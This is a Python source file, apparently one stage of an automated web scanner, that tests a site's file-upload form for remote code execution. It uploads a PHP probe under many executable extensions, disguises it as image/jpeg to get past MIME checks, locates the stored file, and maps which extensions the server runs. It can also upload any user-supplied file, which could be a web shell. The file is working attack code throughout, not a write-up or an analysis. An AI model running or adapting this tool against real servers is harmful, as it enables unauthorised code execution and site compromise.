# stages/s7_payload.py
import os
import re
import time
import hashlib
import random
import string
from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status, polite_delay, stage_budget_ok
from stages.s6_control import locate_stored_file, jpeg_bytes, snapshot_files, listing_pages

PROBE = b"<?php echo 7*191; ?>"
EXEC_MAP_EXTS = [".php", ".php5", ".phtml", ".php2", ".php7", ".phar", ".inc", ".shtml"]


def find_probe_file(ctx, res, final_filename, ext, pages, before_snapshot, action_url,
                    exclude_names=()):
    """P6-3: cari file probe baru, abaikan file yang sudah ada sebelum upload."""
    base = str(ctx.target.base_url).rstrip("/")
    ext_clean = ext.lstrip(".")

    def _is_new(path_or_name):
        name = path_or_name.rsplit("/", 1)[-1]
        return not (before_snapshot and name in before_snapshot)

    # 1. Nama persis di response
    for c in re.findall(r"""["']?([\w\-/\.%]*""" + re.escape(final_filename) + r""")["']?""", res.text):
        if not _is_new(c):
            continue
        u = c if c.startswith("http") else base + "/" + c.lstrip("/")
        try:
            vr = ctx.client.get(u)
            if vr.status_code == 200:
                return u
        except Exception:
            pass

    # 2. Kandidat umum berekstensi sama di response
    if ext_clean:
        pat = r"""["']?([\w\-/\.%]+\.""" + re.escape(ext_clean) + r""")["']?"""
        for c in re.findall(pat, res.text, re.I):
            if not _is_new(c):
                continue
            low = c.lower()
            base_name = c.rsplit("/", 1)[-1].lower()
            if base_name in exclude_names:      # P7-7: action script bukan probe
                continue
            if any(bad in low for bad in ("index", "config", "logout", "login",
                                           "header", "footer", "main.", "home.")):
                continue
            u = c if c.startswith("http") else base + "/" + c.lstrip("/")
            try:
                vr = ctx.client.get(u)
                if vr.status_code == 200:
                    return u
            except Exception:
                pass

    # 3. Listing diff
    after = snapshot_files(ctx, pages)
    new_files = after - (before_snapshot or set())
    for name in new_files:
        if ext_clean and not name.endswith(ext):
            continue
        for d in ["/uploads/gallery/", "/uploads/", "/gallery/", "/images/",
                  "/files/", "/media/", "/assets/"]:
            u = base + d + name
            try:
                vr = ctx.client.get(u)
                if vr.status_code == 200:
                    return u
            except Exception:
                pass

    # 4. Blind probing nama kiriman
    for d in ["/uploads/gallery/", "/uploads/", "/gallery/", "/images/",
              "/files/", "/media/", "/assets/"]:
        u = base + d + final_filename
        try:
            vr = ctx.client.get(u)
            if vr.status_code == 200:
                return u
        except Exception:
            pass

    return None

class S7Payload(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 7 - Payload PHP"

    def can_run(self, ctx: ScanContext) -> bool:
        return not ctx.aborted and ctx.verdict == "GO"

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Mengirim payload dan memetakan eksekusi...")

        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}

        sent_md5 = hashlib.md5(PROBE).hexdigest()
        pages = listing_pages(ctx, form)

        # 1. File kustom user (kalau ada)
        if ctx.local_file_path and os.path.exists(ctx.local_file_path):
            user_filename = os.path.basename(ctx.local_file_path)
            with open(ctx.local_file_path, "rb") as f:
                user_content = f.read()

            mime_user = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"
            print(f"      -> Mengunggah file kustom: {user_filename} ({mime_user})")

            if form.get("array_field") or field_name.endswith("[]"):
                files_user = [(field_name, (user_filename, user_content, mime_user))]
            else:
                files_user = {field_name: (user_filename, user_content, mime_user)}

            try:
                polite_delay(0.3, 1.0)
                res_user = ctx.client.post(action_url, files=files_user, data=data_fields, headers=ajax_headers)
                record_status(ctx, res_user.status_code)
                ctx.attempts.append({
                    "kind": "user",
                    "filename": user_filename,
                    "posted_to": action_url,
                    "url": "Lokasi file user tidak terverifikasi",
                    "marker": "NONE",
                    "status": res_user.status_code,
                })
            except Exception as e:
                print(f"         [!] Error upload file user: {e}")

        # 2. P5-14 + P6-3: exec_map per ekstensi
        exec_map = {}
        first_stored_attempt = None
        exec_attempt = None
        mime_probe = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"
        req_count = 0

        before = snapshot_files(ctx, pages)

        # P7-7: nama probe unik per run + action script dikecualikan
        tok = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        sent_exclude = {action_url.rstrip("/").rsplit("/", 1)[-1].lower()}

        for ext in EXEC_MAP_EXTS:
            req_count += 1
            if not stage_budget_ok(ctx, 7, req_count):
                print("      [!] Budget request Tahap 7 habis atau diblokir. Berhenti.")
                break

            final_filename = f"probe{tok}{ext}"
            polite_delay(0.5, 1.2)

            try:
                if form.get("array_field") or field_name.endswith("[]"):
                    files = [
                        (field_name, ("safe.jpg", jpeg_bytes(), "image/jpeg")),
                        (field_name, (final_filename, PROBE, mime_probe)),
                    ]
                else:
                    files = {field_name: (final_filename, PROBE, mime_probe)}

                res = ctx.client.post(action_url, files=files, data=data_fields, headers=ajax_headers)
                record_status(ctx, res.status_code)

                stored_url = find_probe_file(
                    ctx, res, final_filename, ext, pages, before, action_url,
                    exclude_names=sent_exclude
                )

                if not stored_url:
                    # P7-7: 'tidak ditemukan' BUKAN 'file tidak ada'
                    exec_map[ext] = "NOT_FOUND"
                    print(f"         {ext:8s} -> NOT_FOUND")
                    continue

                vr = ctx.client.get(stored_url)
                body = vr.text
                ct = (vr.headers.get("content-type") or "").lower()

                if vr.status_code == 404:
                    exec_map[ext] = "404"
                elif "1337" in body and "<?php" not in body:
                    exec_map[ext] = "EXEC"
                else:
                    exec_map[ext] = "SOURCE"

                print(f"         {ext:8s} -> {exec_map[ext]} (ct={ct}, url={stored_url})")

                attempt = {
                    "kind": "probe",
                    "filename": final_filename,
                    "url": stored_url,
                    "marker": "1337",
                    "status": res.status_code,
                    "sent_md5": sent_md5,
                    "initial_executed": exec_map[ext] == "EXEC",
                }

                if first_stored_attempt is None:
                    first_stored_attempt = attempt
                if exec_map[ext] == "EXEC" and exec_attempt is None:
                    exec_attempt = attempt

                # update snapshot supaya ext berikutnya bisa lihat file baru lagi
                before = snapshot_files(ctx, pages)

            except Exception as e:
                print(f"         [!] Error probe {ext}: {e}")
                exec_map[ext] = "ERROR"

        ctx.phpinfo["exec_map"] = exec_map

        print("      -> Peta eksekusi ekstensi:")
        for ext, status in exec_map.items():
            print(f"         {ext:8s} : {status}")

        if exec_attempt:
            ctx.attempts.append(exec_attempt)
        elif first_stored_attempt:
            ctx.attempts.append(first_stored_attempt)
        else:
            print("      [!] Tidak ada probe yang tersimpan di server.")
            ctx.verdict = "UPLOAD_OK_NO_EXEC"
            ctx.evidence.append("Probe 7*191 tidak tersimpan di semua ekstensi")